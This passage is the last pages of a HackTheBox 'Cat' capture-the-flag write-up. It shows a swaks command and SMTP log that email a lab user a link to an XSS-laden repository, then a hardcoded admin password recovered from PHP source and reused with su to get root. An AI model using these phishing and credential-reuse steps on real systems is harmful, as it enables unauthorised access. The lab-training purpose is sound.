   Let's send it to Description when creating a repository, don't forget to note the repository name:




   You also need to remember to create any empty file!
file:///home/core/Downloads/HackTheBox Cat.html                                                         22/25

## Page 23

2/2/25, 1:13 PM                                       HackTheBox Cat




   Now let's send jobert a link to our repository (I had to send the link many times, and also
   remember to double-check that the scheduler didn't destroy our repository):


     swaks --to "jobert@localhost" --from "axel@localhost" --header "Subject: click
     link" --body "http://localhost:3000/axel/xss" --server localhost --port 2525 --
     timeout 30s
     === Trying localhost:2525...
     === Connected to localhost.
     <-    220 cat.htb ESMTP Sendmail 8.15.2/8.15.2/Debian-18; Sun, 2 Feb 2025 08:39:36
     GMT; (No UCE/UBE) logging access from: localhost(OK)-localhost [127.0.0.1]
      -> EHLO vm
     <-    250-cat.htb Hello localhost [127.0.0.1], pleased to meet you
     <-    250-ENHANCEDSTATUSCODES
     <-    250-PIPELINING
     <-    250-EXPN
     <-    250-VERB
     <-    250-8BITMIME
     <-    250-SIZE
     <-    250-DSN
     <-    250-ETRN
     <-    250-AUTH DIGEST-MD5 CRAM-MD5
     <-    250-DELIVERBY
     <-    250 HELP
      -> MAIL FROM:<axel@localhost>
     <-    250 2.1.0 <axel@localhost>... Sender ok
      -> RCPT TO:<jobert@localhost>
     <-    250 2.1.5 <jobert@localhost>... Recipient ok
      -> DATA
     <-    354 Enter mail, end with "." on a line by itself
      -> Date: Sun, 02 Feb 2025 11:39:36 +0300
file:///home/core/Downloads/HackTheBox Cat.html                                                  23/25

## Page 24

2/2/25, 1:13 PM                                       HackTheBox Cat

      -> To: jobert@localhost
      -> From: axel@localhost
      -> Subject: click link
      -> Message-Id: <20250202113936.006274@vm>
      -> X-Mailer: swaks v20201014.0 jetmore.org/john/code/swaks/
      ->
      -> http://localhost:3000/axel/xss
      ->
      ->
      -> .
     <-    250 2.0.0 5128daGS009077 Message accepted for delivery
      -> QUIT
     <-    221 2.0.0 cat.htb closing connection
     === Connection closed with remote host.



   Finally, we should catch the source code of the index.php file , in which the password is
   hardcoded:




   Decoding via CyberChef :


     <?php
     $valid_username = 'admin';
     $valid_password = 'IKw75eR0MR7CMIxhH0';
     ...



   And we try to use this password for the root user via su :


     $ su
     IKw75eR0MR7CMIxhH0




   Superuser flag




file:///home/core/Downloads/HackTheBox Cat.html                                                24/25

## Page 25

2/2/25, 1:13 PM                                   HackTheBox Cat




file:///home/core/Downloads/HackTheBox Cat.html                    25/25
